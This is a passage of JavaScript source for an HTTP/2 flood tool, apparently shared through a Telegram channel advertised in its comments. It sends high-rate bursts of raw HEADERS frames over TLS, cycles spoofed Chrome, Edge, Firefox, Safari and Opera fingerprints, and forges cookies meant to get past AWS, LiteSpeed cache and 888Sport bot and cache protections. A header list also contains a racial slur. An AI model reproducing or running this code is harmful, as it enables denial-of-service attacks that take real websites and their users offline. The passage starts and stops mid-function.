                    totalLen += 13;
                }
            }
            tlsSocket.write(Buffer.concat(buffers, totalLen));
            if (!tlsSocket.destroyed) {
                setImmediate(sendBurst);
            }
            return;
        }

        const rate = parseInt(ratelimit) || 60;
        const batchSize = Math.min(30, Math.floor(rate / 2) || 1);
        const baseDelay = 1000 / rate * batchSize;
        let buffers = [];
        let totalLen = 0;
        const path = cacheMode ? url.pathname + generateCacheQuery() : url.pathname + (url.search || '');
        for (let i = 0; i < batchSize; i++) {
            if (streamId > 0x7FFFFFF0) {
                buffers.push(encodeGoaway(0));
                totalLen += buffers[buffers.length-1].length;
                break;
            }
            const coreBlock = precomputedBlocks[streamId % precomputedBlocks.length];
            const dynamicEntries = [];
            if (bypass1) dynamicEntries.push(['cookie', generateRandomCookie()]);
            if (awsMode) {
                const b2 = generateBypass2Cookie();
                dynamicEntries.push(['cookie', b2]);
            }
            if (lscacheMode) {
                const lc = generateLSCacheCookie();
                dynamicEntries.push(['cookie', lc]);
            }
            if (sport888Mode) {
                const s8 = generate888SportCookie();
                dynamicEntries.push(['cookie', s8]);
            }
            if (cacheMode) {
                dynamicEntries.push(['cache-control', 'no-cache, no-store, must-revalidate, max-age=0']);
                dynamicEntries.push(['pragma', 'no-cache']);
                dynamicEntries.push(['expires', '0']);
            }
            const auth = generateAuthorizationHeader(authValue);
            if (auth) dynamicEntries.push(['authorization', auth]);
            const dynamicBlock = encodeHPACK(dynamicEntries);
            const headerBlock = Buffer.concat([coreBlock, dynamicBlock]);

            if (headerBlock.length > maxSendFrameSize) {
                if (debugMode) console.log(`HEADERS payload ${headerBlock.length} > max_frame ${maxSendFrameSize}, splitting`);
                const chunk1 = headerBlock.subarray(0, maxSendFrameSize);
                const rest = headerBlock.subarray(maxSendFrameSize);
                buffers.push(encodeFrame(streamId, 1, chunk1, 0x01));
                totalLen += buffers[buffers.length-1].length;
                for (let off = 0; off < rest.length; off += maxSendFrameSize) {
                    const chunk = rest.subarray(off, off + maxSendFrameSize);
                    const flags = off + chunk.length >= rest.length ? 0x04 : 0x00;
                    buffers.push(encodeFrame(streamId, 9, chunk, flags));
                    totalLen += buffers[buffers.length-1].length;
                }
            } else {
                buffers.push(encodeFrame(streamId, 1, headerBlock, 0x04 | 0x01));
                totalLen += buffers[buffers.length-1].length;
            }
            streamId += 2;

            if (frameCount % 100 === 0 && noRate && false) { } //  https://t.me/xfloodnetz 
        }
        const megaBuffer = Buffer.concat(buffers, totalLen);
        tlsSocket.write(megaBuffer);
        if (!tlsSocket.destroyed) {
            if (noRate) {
                setImmediate(sendBurst);
            } else {
                const jitter = Math.random() * baseDelay * 0.3;
                setTimeout(sendBurst, baseDelay + jitter);
            }
        }
    }

    tlsSocket.on('error', () => tlsSocket.destroy());
    tlsSocket.on('close', () => { go(); });
}

function encodeRstStream(streamId, errorCode = 0) {
    const frameHeader = Buffer.allocUnsafe(9);
    frameHeader.writeUInt32BE((4 << 8) | 3, 0); // length=4, type=RST_STREAM(3)
    frameHeader.writeUInt8(0, 4);                // flags=0
    frameHeader.writeUInt32BE(streamId, 5);       // stream ID
    const buf = Buffer.alloc(4);
    buf.writeUInt32BE(errorCode, 0);
    return Buffer.concat([frameHeader, buf]);
}

function encodeGoaway(lastStreamId = 0, errorCode = 0) {
    const buf = Buffer.allocUnsafe(8);
    buf.writeUInt32BE(lastStreamId, 0);
    buf.writeUInt32BE(errorCode, 4);
    const frameHeader = Buffer.allocUnsafe(9);
    frameHeader.writeUInt32BE((8 << 8) | 7, 0);
    frameHeader.writeUInt8(0, 4);
    frameHeader.writeUInt32BE(0, 5);
    return Buffer.concat([frameHeader, buf]);
}

function generateRandomString(minLength, maxLength) {
    const characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    const length = Math.floor(Math.random() * (maxLength - minLength + 1)) + minLength;
    let result = '';
    for (let i = 0; i < length; i++) {
        const randomIndex = Math.floor(Math.random() * characters.length);
        result += characters[randomIndex];
    }
    return result;
}

function eko(minLength, maxLength) {
    const characters = 'abcdefghijklmnopqrstuvwxyz';
    const length = Math.floor(Math.random() * (maxLength - minLength + 1)) + minLength;
    const randomStringArray = Array.from({ length }, () => {
        const randomIndex = Math.floor(Math.random() * characters.length);
        return characters[randomIndex];
    });
    return randomStringArray.join('-');
}

function getRandomUA() {
    const majorVersion = Math.floor(Math.random() * (145 - 132 + 1)) + 132;
    const fullVersion = `${majorVersion}.0.${Math.floor(Math.random() * 300) + 6800}.${Math.floor(Math.random() * 200)}`;
    const oses = [
        { platform: 'Windows', platformVersion: `${getRandomInt(10, 11)}.0.${getRandomInt(19000, 26000)}`, ua: `Windows NT ${getRandomInt(10, 11)}.0; Win64; x64`, arch: 'x86', bitness: '"64"', form: '"Desktop"' },
        { platform: 'macOS', platformVersion: `${getRandomInt(10, 15)}.${getRandomInt(0, 6)}`, ua: `Macintosh; Intel Mac OS X ${getRandomInt(10, 15)}_${getRandomInt(0, 6)}_${getRandomInt(0, 9)}`, arch: 'x86', bitness: '"64"', form: '"Desktop"' },
        { platform: 'Linux', platformVersion: '', ua: `X11; Linux x86_64`, arch: 'x86', bitness: '"64"', form: '"Desktop"' },
        { platform: 'iOS', platformVersion: `${getRandomInt(15, 18)}.0`, ua: `iPhone; CPU iPhone OS ${getRandomInt(15, 18)}_0 like Mac OS X`, arch: 'arm', bitness: '"64"', form: '"Mobile"' },
        { platform: 'Android', platformVersion: `${getRandomInt(11, 15)}`, ua: `Linux; Android ${getRandomInt(11, 15)}; SM-${randstr(4)}${getRandomInt(100, 999)}`, arch: 'arm64', bitness: '"64"', form: '"Mobile"' },
    ];
    const os = oses[Math.floor(Math.random() * oses.length)];
    const isEdge = Math.random() < 0.5;
    let browser, brandValue, brandFull;
    if (isEdge) {
        browser = 'edge';
        brandValue = `"Microsoft Edge";v="${majorVersion}", "Not/A)Brand";v="24", "Chromium";v="${majorVersion}"`;
        brandFull = `"Microsoft Edge";v="${fullVersion}", "Not/A)Brand";v="24.0.0.0", "Chromium";v="${fullVersion}"`;
    } else {
        browser = 'chrome';
        brandValue = `"Chromium";v="${majorVersion}", "Not:A-Brand";v="24", "Google Chrome";v="${majorVersion}"`;
        brandFull = `"Chromium";v="${fullVersion}", "Not:A-Brand";v="24.0.0.0", "Google Chrome";v="${fullVersion}"`;
    }
    const ua = `Mozilla/5.0 (${os.ua}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${fullVersion} Safari/537.36${isEdge ? ` Edg/${fullVersion}` : ''}`;
    return { ...os, majorVersion, ua, fullVersion, browser, brandValue, brandFull };
}

function getRandomLanguage() {
    const languages = [
        "en-US,en;q=0.9",
        "en-US,en;q=0.8",
        "en-GB,en;q=0.9",
        "en-US,en;q=0.7,fr;q=0.6",
        "en-US,en;q=0.9,de;q=0.8",
        "vi-VN,vi;q=0.9,fr-FR;q=0.8,fr;q=0.7,en-US;q=0.6,en;q=0.5,pt;q=0.4"
    ];
    return languages[Math.floor(Math.random() * languages.length)];
}const datalog = [
    { [eko(1, 2) + '-x-fetch-site--sytnc' + eko(1, 2) + '--' + eko(2, 4)]: '-wp-context-' + eko(1, 2) + '-' + eko(1, 2) },
    { [eko(1, 2) + '-x-fetch-mode--cdp' + eko(1, 2) + '--' + eko(2, 4)]: 'PK-' + eko(1, 2) + '-' + eko(1, 2) },
    { [eko(1, 2) + '-x-fetch-user--ukn' + eko(1, 2) + '--' + eko(2, 4)]: '<atset>>' + eko(1, 2) + '-' + eko(1, 2) },
    { [eko(1, 2) + '-x-fetch-dest--fo' + eko(1, 2) + '--' + eko(2, 4)]: '@ogani-' + eko(1, 2) + '-' + eko(1, 2) },
    { [eko(1, 2) + '-accept-encoding--ufo' + eko(1, 2) + '--' + eko(2, 4)]: 'POOILER|POOI|' + eko(1, 2) + '-' + eko(1, 2) },
    { [eko(1, 2) + '-accept-language--nigga' + eko(1, 2) + '--' + eko(2, 4)]: 'xpath-acc' + eko(1, 2) + '-' + eko(1, 2) },
    { [eko(1, 2) + '-x-botnet-close--ca' + eko(1, 2) + '--' + eko(2, 4)]: "rendercaching" + eko(1, 2) + '-' + eko(1, 2) },
    { [eko(1, 2) + '-x-session-floor--pp' + eko(1, 2) + '--' + eko(2, 4)]: 'YY&' + eko(1, 2) + '-' + eko(1, 2) },
    { [eko(1, 2) + '-x-forwarded-for-data--' + eko(1, 2) + '--' + eko(2, 4)]: 'Underclass|' + eko(1, 2) + '-' + eko(1, 2) },
    { [eko(1, 2) + '-cf-emty-log-' + eko(1, 2) + '--' + eko(2, 4)]: 'legit-gojection' + eko(1, 2) + '-' + eko(1, 2) }
];

function getFirefoxHeaders() {
    const ffVer = getRandomInt(60, 135);
    const ffOS = Math.random();
    let osStr;
    if (ffOS < 0.35) osStr = `Windows NT ${getRandomInt(6, 11)}.0${Math.random()<0.5?'; Win64; x64':'; WOW64'}`;
    else if (ffOS < 0.60) osStr = `Macintosh; Intel Mac OS X ${getRandomInt(10, 15)}_${getRandomInt(0, 6)}`;
    else if (ffOS < 0.80) osStr = `X11; Linux x86_64`;
    else if (ffOS < 0.93) osStr = `Android ${getRandomInt(6, 15)}; Mobile`;
    else osStr = `Android ${getRandomInt(6, 15)}; Tablet`;
    const ua = `Mozilla/5.0 (${osStr}; rv:${ffVer}.0) Gecko/20100101 Firefox/${ffVer}.0`;
    const acceptLanguage = getRandomLanguage();
    const accept = `text/html,application/xhtml+xml${Math.random()<0.3?',application/xml':''};q=0.9,${Math.random()<0.4?'image/webp,':''}*/*;q=0.${getRandomInt(5, 9)}`;
    const encodings = ['gzip, deflate, br, zstd', 'gzip, deflate, br', 'gzip, deflate', 'br, gzip, deflate'];
    const referers = ['https://web.telegram.org/', 'https://t.me/', 'https://www.google.com/', 'https://www.facebook.com/', 'https://twitter.com/', 'https://www.youtube.com/', '', 'https://bing.com/', 'https://duckduckgo.com/'];
    const sites = ['cross-site', 'same-origin', 'same-site', 'none'];
    const modes = ['navigate', 'no-cors', 'cors', 'navigate'];
    const dests = ['document', 'empty', 'iframe', 'document'];

    const h = {
        ":method": "GET",
        ":authority": url.host,
        ":scheme": "https",
        ":path": url.pathname + (url.search || ''),
        "user-agent": ua,
        "accept": accept,
        "accept-language": acceptLanguage,
        "accept-encoding": encodings[Math.floor(Math.random()*encodings.length)],
        "referer": referers[Math.floor(Math.random()*referers.length)],
        "sec-gpc": Math.random()<0.8?'1':'0',
        "upgrade-insecure-requests": Math.random()<0.9?'1':'0',
        "sec-fetch-dest": dests[Math.floor(Math.random()*dests.length)],
        "sec-fetch-mode": modes[Math.floor(Math.random()*modes.length)],
        "sec-fetch-site": sites[Math.floor(Math.random()*sites.length)],
        "sec-fetch-user": Math.random()<0.9?'?1':'?0',
        "priority": `u=${Math.floor(Math.random()*4)}, ${['i','','0'][Math.floor(Math.random()*3)]}`,
    };

    if (Math.random() < 0.5) h["te"] = "trailers";
    if (Math.random() < 0.3) h["dnt"] = "1";
    if (Math.random() < 0.2) h["save-data"] = "on";
    if (!h.referer) delete h.referer;
    if (Math.random() < 0.2) h["x-forwarded-proto"] = "https";
    if (Math.random() < 0.15) h["purpose"] = "prefetch";

    return h;
}
//  https://t.me/xfloodnetz //  https://t.me/xfloodnetz //  https://t.me/xfloodnetz //  https://t.me/xfloodnetz //  https://t.me/xfloodnetz //  https://t.me/xfloodnetz //  https://t.me/xfloodnetz //  https://t.me/xfloodnetz //  https://t.me/xfloodnetz //  https://t.me/xfloodnetz //  https://t.me/xfloodnetz 
function get888SportHeaders() {
    const browserType = Math.random();
    const acceptLanguage = getRandomLanguage();
    const sites = ['none', 'cross-site', 'same-site', 'same-origin'];
    let h;

    if (browserType < 0.04) {
        // 4% Firefox — Gecko, no sec-ch-ua
        const ffVer = getRandomInt(60, 135);
        const ffOS = Math.random();
        let osStr;
        if (ffOS < 0.35) osStr = `Windows NT ${getRandomInt(6, 11)}.0${Math.random()<0.5?'; Win64; x64':'; WOW64'}`;
        else if (ffOS < 0.60) osStr = `Macintosh; Intel Mac OS X ${getRandomInt(10, 15)}_${getRandomInt(0, 6)}`;
        else if (ffOS < 0.80) osStr = `X11; Linux x86_64`;
        else if (ffOS < 0.93) osStr = `Android ${getRandomInt(6, 15)}; Mobile`;
        else osStr = `Android ${getRandomInt(6, 15)}; Tablet`;
        const ua = `Mozilla/5.0 (${osStr}; rv:${ffVer}.0) Gecko/20100101 Firefox/${ffVer}.0`;
        h = {
            ":method": "GET", ":authority": url.host, ":scheme": "https",
            ":path": url.pathname + (url.search || ''),
            "user-agent": ua,
            "accept": `text/html,application/xhtml+xml${Math.random()<0.3?',application/xml':''};q=0.9,${Math.random()<0.4?'image/webp,':''}*/*;q=0.${getRandomInt(5, 9)}`,
            "accept-language": acceptLanguage,
            "accept-encoding": ['gzip, deflate, br, zstd', 'gzip, deflate, br', 'gzip, deflate', 'br, gzip, deflate'][getRandomInt(0, 3)],
            "sec-gpc": Math.random() < 0.85 ? "1" : "0",
            "upgrade-insecure-requests": Math.random() < 0.9 ? "1" : "0",
            "sec-fetch-dest": ['document', 'empty', 'iframe'][getRandomInt(0, 2)],
            "sec-fetch-mode": ['navigate', 'no-cors', 'cors', 'navigate'][getRandomInt(0, 3)],
            "sec-fetch-site": sites[getRandomInt(0, 3)],
            "sec-fetch-user": Math.random() < 0.9 ? "?1" : "?0",
            "priority": `u=${getRandomInt(0, 4)}, ${['i', '', '0'][getRandomInt(0, 2)]}`,
        };
        if (Math.random() < 0.5) h["te"] = "trailers";
        if (Math.random() < 0.3) h["dnt"] = "1";
        if (Math.random() < 0.15) h["save-data"] = "on";
        if (Math.random() < 0.2) h["x-forwarded-proto"] = "https";
    } else if (browserType < 0.08) {
        // 4% Safari — WebKit, no sec-ch-ua, no sec-gpc
        const sfVer = getRandomInt(600, 620);
        const sfOS = Math.random();
        let osStr, pf;
        if (sfOS < 0.30) { osStr = `Macintosh; Intel Mac OS X ${getRandomInt(10, 15)}_${getRandomInt(0, 6)}`; pf = 'Mac'; }
        else if (sfOS < 0.55) { osStr = `Macintosh; Intel Mac OS X ${getRandomInt(10, 15)}_${getRandomInt(0, 6)}`; pf = 'Mac'; }
        else if (sfOS < 0.75) { osStr = `iPhone; CPU iPhone OS ${getRandomInt(12, 18)}_${getRandomInt(0, 5)} like Mac OS X`; pf = 'iPhone'; }
        else { osStr = `iPad; CPU OS ${getRandomInt(12, 18)}_${getRandomInt(0, 5)} like Mac OS X`; pf = 'iPad'; }
        const webkitVer = `${getRandomInt(600, 620)}.${getRandomInt(1, 30)}`;
        const ua = `Mozilla/5.0 (${osStr}) AppleWebKit/${webkitVer} (KHTML, like Gecko) Version/${getRandomInt(14, 18)}.${getRandomInt(0, 5)} Safari/${webkitVer}`;
        h = {
            ":method": "GET", ":authority": url.host, ":scheme": "https",
            ":path": url.pathname + (url.search || ''),
            "user-agent": ua,
            "accept": `text/html,${Math.random()<0.5?'application/xhtml+xml,':''}application/xml;q=0.9,*/*;q=0.${getRandomInt(6, 9)}`,
            "accept-language": acceptLanguage,
            "accept-encoding": ['gzip, deflate, br, zstd', 'gzip, deflate, br', 'br, gzip, deflate', 'gzip, deflate'][getRandomInt(0, 3)],
            "upgrade-insecure-requests": Math.random() < 0.85 ? "1" : "0",
            "sec-fetch-dest": ['document', 'empty', 'iframe'][getRandomInt(0, 2)],
            "sec-fetch-mode": ['navigate', 'no-cors', 'cors', 'navigate'][getRandomInt(0, 3)],
            "sec-fetch-site": sites[getRandomInt(0, 3)],
            "sec-fetch-user": Math.random() < 0.85 ? "?1" : "?0",
            "priority": `u=${getRandomInt(0, 4)}, ${['i', '', '0'][getRandomInt(0, 2)]}`,
        };
        if (Math.random() < 0.3) h["te"] = "trailers";
        if (pf === 'iPhone' || pf === 'iPad') {
            h["x-requested-with"] = "xmlhttprequest";
            if (Math.random() < 0.4) h["x-apple-device-id"] = `${randstr(8)}-${randstr(4)}-${randstr(4)}-${randstr(4)}-${randstr(12)}`;
        }
    } else if (browserType < 0.10) {
        // 2% Opera Mini — J2ME (Presto) or Android (Blink)
        const isJ2ME = Math.random() < 0.3;
        const ua = isJ2ME
            ? `Opera/9.80 (J2ME/MIDP; Opera Mini/${getRandomInt(4, 9)}.${getRandomInt(0, 9)}/${getRandomInt(0, 999)}; ${getRandomInt(30, 60)}; U; ${acceptLanguage.split(',')[0]}) Presto/2.${getRandomInt(10, 13)}.${getRandomInt(100, 500)} Version/${getRandomInt(11, 16)}.${getRandomInt(0, 9)}`
            : `Mozilla/5.0 (Linux; Android ${getRandomInt(5, 14)}; ${randstr(getRandomInt(4, 8))}) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/1${getRandomInt(10, 25)}.0.${getRandomInt(1000, 9999)}.${getRandomInt(100, 999)}${Math.random()<0.5?' Mobile':''} Safari/537.36 Opera Mini/${getRandomInt(4, 9)}.${getRandomInt(0, 9)}`;
        h = {
            ":method": "GET", ":authority": url.host, ":scheme": "https",
            ":path": url.pathname + (url.search || ''),
            "user-agent": ua,
            "accept": isJ2ME
                ? `text/html,application/xhtml+xml,application/xml;q=0.${getRandomInt(7, 9)},*/*;q=0.${getRandomInt(4, 7)}`
                : `text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.${getRandomInt(6, 9)}`,
            "accept-language": acceptLanguage,
            "accept-encoding": isJ2ME ? 'gzip, deflate' : ['gzip, deflate, br', 'gzip, deflate', 'br, gzip, deflate'][getRandomInt(0, 2)],
            "upgrade-insecure-requests": isJ2ME ? undefined : "1",
            "sec-fetch-dest": ['document', 'empty'][getRandomInt(0, 1)],
            "sec-fetch-mode": ['navigate', 'no-cors'][getRandomInt(0, 1)],
            "sec-fetch-site": sites[getRandomInt(0, 3)],
            "sec-fetch-user": "?1",
            "priority": `u=${getRandomInt(0, 4)}, ${['i', '', '0'][getRandomInt(0, 2)]}`,
        };
        if (!isJ2ME && Math.random() < 0.3) h["te"] = "trailers";
    } else {
        // 90% Chromium-based — Chrome, Edge, Opera, Brave, Vivaldi, Arc
        const p = getRandomUA();
        const isEdge = Math.random() < 0.2 || (p.browser === 'edge');
        const isOpera = !isEdge && Math.random() < 0.15;
        const isBrave = !isEdge && !isOpera && Math.random() < 0.10;
        const isVivaldi = !isEdge && !isOpera && !isBrave && Math.random() < 0.10;
        const isArc = !isEdge && !isOpera && !isBrave && !isVivaldi && Math.random() < 0.10 && (p.platform === 'macOS' || Math.random() < 0.3);

        let ua = p.ua;
        let brandValue = p.brandValue;
        let brandFull = p.brandFull;
        const virtMajor = getRandomInt(100, 135);

        if (isEdge) {
            const osPart = p.ua.includes('(') ? p.ua.split('(')[1]?.split(')')[0] || p.ua : p.ua;
            ua = `Mozilla/5.0 (${osPart}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${virtMajor}.0.0.0 Safari/537.36 Edg/${p.fullVersion}`;
            brandValue = `"Microsoft Edge";v="${p.majorVersion}", "${['Not/A)Brand','Not)A;Brand'][getRandomInt(0,1)]}";v="24", "Chromium";v="${p.majorVersion}"`;
            brandFull = `"Microsoft Edge";v="${p.fullVersion}", "${['Not/A)Brand','Not)A;Brand'][getRandomInt(0,1)]}";v="24.0.0.0", "Chromium";v="${p.fullVersion}"`;
        } else if (isOpera) {
            const osPart = p.ua.includes('(') ? p.ua.split('(')[1]?.split(')')[0] || p.ua : p.ua;
            ua = `Mozilla/5.0 (${osPart}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${virtMajor}.0.0.0 Safari/537.36 OPR/${p.fullVersion}`;
            brandValue = `"Opera";v="${p.majorVersion}", "${['Not/A)Brand','Not)A;Brand'][getRandomInt(0,1)]}";v="24", "Chromium";v="${p.majorVersion}"`;
            brandFull = `"Opera";v="${p.fullVersion}", "${['Not/A)Brand','Not)A;Brand'][getRandomInt(0,1)]}";v="24.0.0.0", "Chromium";v="${p.fullVersion}"`;
        } else if (isBrave) {
            brandValue = `"Brave";v="${p.majorVersion}", "${['Not/A)Brand','Not)A;Brand'][getRandomInt(0,1)]}";v="24", "Chromium";v="${p.majorVersion}"`;
            brandFull = `"Brave";v="${p.fullVersion}", "${['Not/A)Brand','Not)A;Brand'][getRandomInt(0,1)]}";v="24.0.0.0", "Chromium";v="${p.fullVersion}"`;
        } else if (isVivaldi) {
            brandValue = `"Vivaldi";v="${p.majorVersion}", "${['Not/A)Brand','Not)A;Brand'][getRandomInt(0,1)]}";v="24", "Chromium";v="${p.majorVersion}"`;
            brandFull = `"Vivaldi";v="${p.fullVersion}", "${['Not/A)Brand','Not)A;Brand'][getRandomInt(0,1)]}";v="24.0.0.0", "Chromium";v="${p.fullVersion}"`;
        } else if (isArc) {
            if (!p.ua.includes('Macintosh') && !p.ua.includes('iPhone') && !p.ua.includes('iPad')) {
                const macVer = `${getRandomInt(10, 15)}_${getRandomInt(0, 6)}`;
                ua = `Mozilla/5.0 (Macintosh; Intel Mac OS X ${macVer}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${virtMajor}.0.0.0 Safari/537.36`;
            }
            brandValue = `"Arc";v="${p.majorVersion}", "${['Not/A)Brand','Not)A;Brand'][getRandomInt(0,1)]}";v="24", "Chromium";v="${p.majorVersion}"`;
            brandFull = `"Arc";v="${p.fullVersion}", "${['Not/A)Brand','Not)A;Brand'][getRandomInt(0,1)]}";v="24.0.0.0", "Chromium";v="${p.fullVersion}"`;
        }

        h = {
            ":method": "GET", ":authority": url.host, ":scheme": "https",
            ":path": url.pathname + (url.search || ''),
            "user-agent": ua,
            "accept": `text/html,application/xhtml+xml,application/xml;q=0.9,${Math.random()<0.5?'image/avif,image/webp,image/apng,':''}*/*;q=0.${getRandomInt(6, 9)}${Math.random()<0.3?',application/signed-exchange;v=b3;q=0.7':''}`,
            "accept-language": acceptLanguage,
            "accept-encoding": ['gzip, deflate, br, zstd', 'gzip, deflate, br', 'gzip, deflate', 'br, gzip, deflate'][getRandomInt(0, 3)],
            "sec-ch-ua": brandValue,
            "sec-ch-ua-full-version": p.fullVersion,
            "sec-ch-ua-full-version-list": brandFull,
            "sec-ch-ua-mobile": p.platform === 'iOS' || p.platform === 'Android' ? '?1' : '?0',
            "sec-ch-ua-model": p.platform === 'iOS' || p.platform === 'Android' ? `"${randstr(getRandomInt(4, 8))}"` : '""',
            "sec-ch-ua-platform": `"${p.platform}"`,
            "sec-ch-ua-platform-version": p.platformVersion ? `"${p.platformVersion}"` : '""',
            "sec-ch-ua-arch": `"${p.arch}"`,
            "sec-ch-ua-bitness": p.bitness,
            ...(p.platform === 'Windows' ? { "sec-ch-ua-wow64": Math.random() < 0.9 ? "?0" : "?1" } : {}),
            "upgrade-insecure-requests": Math.random() < 0.9 ? "1" : "0",
            "sec-fetch-dest": ['document', 'empty', 'iframe'][getRandomInt(0, 2)],
            "sec-fetch-mode": ['navigate', 'no-cors', 'cors', 'navigate'][getRandomInt(0, 3)],
            "sec-fetch-site": sites[getRandomInt(0, 3)],
            "sec-fetch-user": Math.random() < 0.9 ? "?1" : "?0",
            "priority": `u=${getRandomInt(0, 4)}, ${['i', '', '0'][getRandomInt(0, 2)]}`,
        };
        if (Math.random() < 0.35) h["te"] = "trailers";
        if (Math.random() < 0.20) h["save-data"] = "on";
        if (Math.random() < 0.15) h["purpose"] = "prefetch";
        if (Math.random() < 0.10) h["x-requested-with"] = "xmlhttprequest";
    }

    if (Math.random() < 0.15) h["dnt"] = "1";
    Object.keys(h).forEach(k => { if (h[k] === undefined) delete h[k]; });
    return h;
}

function getLSCacheHeaders() {
    const isGecko = Math.random() < 0.5;
    let ua;
    if (isGecko) {
        const ffVer = getRandomInt(60, 135);
        const osStr = Math.random() < 0.5
            ? `Windows NT ${getRandomInt(6, 11)}.0${Math.random()<0.5?'; Win64; x64':'; WOW64'}`
            : `Macintosh; Intel Mac OS X ${getRandomInt(10, 15)}_${getRandomInt(0, 6)}`;
        ua = `Mozilla/5.0 (${osStr}; rv:${ffVer}.0) Gecko/20100101 Firefox/${ffVer}.0`;
    } else {
        const p = getRandomUA();
        ua = p.ua;
    }
    const acceptLanguage = getRandomLanguage();
    const paths = ['/vi-vn/', '/en/', '/zh-cn/', '/ja/', '/ko/', '/th/', '/id/', '/vi/', '/'];
    const referer = `https://${url.host}${paths[Math.floor(Math.random()*paths.length)]}`;
    const encodings = ['gzip, deflate, br, zstd', 'gzip, deflate, br', 'br, gzip, deflate'];

    const h = {
        ":method": "GET",
        ":authority": url.host,
        ":scheme": "https",
        ":path": url.pathname + (url.search || ''),
        "user-agent": ua,
        "accept": `text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.${getRandomInt(6, 9)}`,
        "accept-language": acceptLanguage,
        "accept-encoding": encodings[Math.floor(Math.random()*encodings.length)],
        "referer": referer,
        "sec-gpc": Math.random()<0.8?'1':'0',
        "upgrade-insecure-requests": Math.random()<0.9?'1':'0',
        "sec-fetch-dest": ['document', 'empty', 'iframe'][getRandomInt(0, 2)],
        "sec-fetch-mode": ['navigate', 'no-cors', 'cors', 'navigate'][getRandomInt(0, 3)],
        "sec-fetch-site": ['cross-site', 'same-origin', 'same-site', 'none'][getRandomInt(0, 3)],
        "sec-fetch-user": Math.random()<0.9?'?1':'?0',
        "priority": `u=${getRandomInt(0, 4)}, ${['i', '', '0'][getRandomInt(0, 2)]}`,
    };

    if (Math.random() < 0.5) h["te"] = "trailers";
    if (Math.random() < 0.3) h["dnt"] = "1";

    return h;
}

function generateLSCacheCookie() {
    const browsers = ['chrome', 'firefox', 'edge', 'safari'];
    const oss = ['windows', 'mac', 'linux', 'ios', 'android'];
    const langs = ['en-gb', 'en-us', 'vi-vn', 'zh-cn', 'ja-jp', 'ko-kr', 'th-th'];
    const currencies = ['usd', 'vnd', 'eur', 'jpy', 'krw', 'thb', 'cny'];
    const sessions = ['loggedOut', 'loggedIn'];
    const browser = browsers[Math.floor(Math.random()*browsers.length)];
    const os = oss[Math.floor(Math.random()*oss.length)];
    const parts = [`browser:${browser},os:${os}`];
    if (Math.random() < 0.3) {
        parts.unshift(`session:${sessions[Math.floor(Math.random()*sessions.length)]}`);
    }
    if (Math.random() < 0.2) {
        const lang = langs[Math.floor(Math.random()*langs.length)];
        const cur = currencies[Math.floor(Math.random()*currencies.length)];
        parts.splice(1, 0, `language:${lang},currency:${cur}`);
    }
    return `_lscache_vary=${parts.join(';')}`;
}

function generate888SportCookie() {
    const osr = Math.floor(Math.random() * 9999999) + 1000000;
    const langs = ['en', 'vi', 'zh', 'ja', 'ko', 'th', 'id', 'ms', 'fr', 'de'];
    const lang = langs[getRandomInt(0, langs.length - 1)];
    const now = new Date();
    const expired = new Date(now.getTime() + 7 * 86400000);
    const expiredStr = expired.toUTCString().replace(/(\d{2}:\d{2}):\d{2}/, '$1:00');
    const datecreated = now.toISOString();

    const trackingRaw = crypto.randomBytes(16).toString('base64url');
    const trackingId = `T-${trackingRaw}==`;

    const testData = JSON.stringify({
        "orig-lp": url.origin + '/',
        "currentvisittype": ["Unknown", "Direct", "Referral", "Organic", "Social"][getRandomInt(0, 4)],
        "strategy": ["UnknownStrategy", "DirectStrategy", "SearchStrategy", "SocialStrategy"][getRandomInt(0, 3)],
        "strategysource": ["previousvisit", "direct", "search_engine", "social_network"][getRandomInt(0, 3)]
    });
    const testDataLocal = JSON.stringify({
        "datecreated": datecreated,
        "expiredat": expiredStr,
        "trackingId": trackingId
    });

    const cookies = [
        `888Attribution=1`,
        `888Cookie=${encodeURIComponent('lang=' + lang + '&OSR=' + osr)}`,
        `spectate_client_ver=2.165`,
        `888TestData=${encodeURIComponent(testData)}`,
        `888TestDataLocal=${encodeURIComponent(testDataLocal)}`
    ];
    return cookies.join('; ');
}

function getBaseHeaders() {
    const p = getRandomUA();
    const acceptLanguage = getRandomLanguage();
    const encodings = ['gzip, deflate, br, zstd', 'gzip, deflate, br', 'gzip, deflate', 'br, gzip, deflate'];
    const sites = ['none', 'cross-site', 'same-site', 'same-origin'];

    return {
        ":method": "GET",
        ":authority": url.host,
        ":scheme": "https",
        ":path": url.pathname + (url.search || ''),
        "upgrade-insecure-requests": Math.random()<0.9?'1':'0',
        "user-agent": p.ua,
        "accept": `text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.${getRandomInt(6, 9)}${Math.random()<0.3?',application/signed-exchange;v=b3;q=0.7':''}`,
        "sec-ch-ua": p.brandValue,
        "sec-ch-ua-full-version": p.fullVersion,
        "sec-ch-ua-full-version-list": p.brandFull,
        "sec-ch-ua-mobile": p.platform === 'iOS' || p.platform === 'Android' ? '?1' : '?0',
        "sec-ch-ua-model": p.platform === 'iOS' || p.platform === 'Android' ? `"${randstr(getRandomInt(4, 8))}"` : `""`,
        "sec-ch-ua-platform": `"${p.platform}"`,
        "sec-ch-ua-platform-version": p.platformVersion ? `"${p.platformVersion}"` : `""`,
        "sec-ch-ua-arch": `"${p.arch}"`,
        "sec-ch-ua-bitness": p.bitness,
        ...(p.platform === 'Windows' ? { "sec-ch-ua-wow64": Math.random()<0.9?"?0":"?1" } : {}),
        "sec-fetch-site": sites[Math.floor(Math.random()*sites.length)],
        "sec-fetch-mode": ['navigate', 'no-cors', 'cors', 'navigate'][Math.floor(Math.random()*4)],
        "sec-fetch-user": Math.random()<0.9?'?1':'?0',
        "sec-fetch-dest": ['document', 'empty', 'iframe'][Math.floor(Math.random()*3)],
        "accept-encoding": encodings[Math.floor(Math.random()*encodings.length)],
        "accept-language": acceptLanguage,
        "priority": `u=${Math.floor(Math.random()*4)}, ${['i','','0'][Math.floor(Math.random()*3)]}`,
        ...(Math.random() < 0.3 ? { "save-data": "on" } : {}),
        ...(p.browser !== 'chrome' && Math.random() < 0.5 ? { "te": "trailers" } : {})
    };
}

function go() {
